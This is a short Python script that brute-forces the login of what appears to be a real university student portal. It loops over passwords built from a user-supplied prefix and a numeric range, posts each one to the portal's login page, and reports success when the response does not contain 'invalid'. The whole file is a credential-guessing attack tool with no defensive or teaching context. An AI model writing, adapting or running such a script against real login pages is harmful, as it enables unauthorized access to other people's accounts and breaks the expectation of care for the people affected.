import requests

# User input
username = input("Enter username: ")
prefix = input("Enter password prefix: ")
start = int(input("Enter starting number of range: "))
end = int(input("Enter ending number of range: "))

login_url = "https://sms.iul.ac.in/Student/login.aspx"  # Example URL

for i in range(start, end+1):
    password = f"{prefix}{i}"
    print(f"Trying password: {password}")
    
    # Payload structure may vary according to the login form
    payload = {
        "username": username,
        "password": password
    }

    response = requests.post(login_url, data=payload)
    
    if "invalid" not in response.text.lower():  # Adjust condition according to page
        print(f"[+] SUCCESS: {username}:{password}")
        break
